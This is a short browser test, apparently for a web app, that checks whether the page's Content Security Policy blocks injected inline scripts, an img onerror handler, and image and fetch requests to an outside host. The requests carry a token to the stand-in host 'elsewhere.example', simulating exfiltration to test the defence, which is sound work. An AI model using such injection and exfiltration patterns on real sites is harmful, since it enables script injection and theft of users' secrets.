import { expect, test } from './app.js'

test('the page runs only its own scripts and talks only to its own servers', async ({ app, context }) => {
  let left = 0
  await context.route('https://elsewhere.example/**', (route) => (left++, route.fulfill({ body: '' })))
  const blocked = await app.evaluate(async () => {
    const seen = []
    document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective))
    const script = document.createElement('script')
    script.textContent = 'window.gotIn = true'
    document.body.append(script)
    const image = document.createElement('img')
    image.setAttribute('onerror', 'window.gotIn = true')
    image.src = 'https://elsewhere.example/?token=secret'
    document.body.append(image)
    await fetch('https://elsewhere.example/?token=secret').catch(() => {})
    await new Promise((resolve) => setTimeout(resolve, 200))
    return { seen: [...new Set(seen)].sort(), gotIn: window.gotIn }
  })
  expect(blocked).toEqual({ seen: ['connect-src', 'img-src', 'script-src-attr', 'script-src-elem'], gotIn: undefined })
  expect(left).toBe(0)
  app.expected.push(/Content Security Policy|elsewhere\.example/)
})
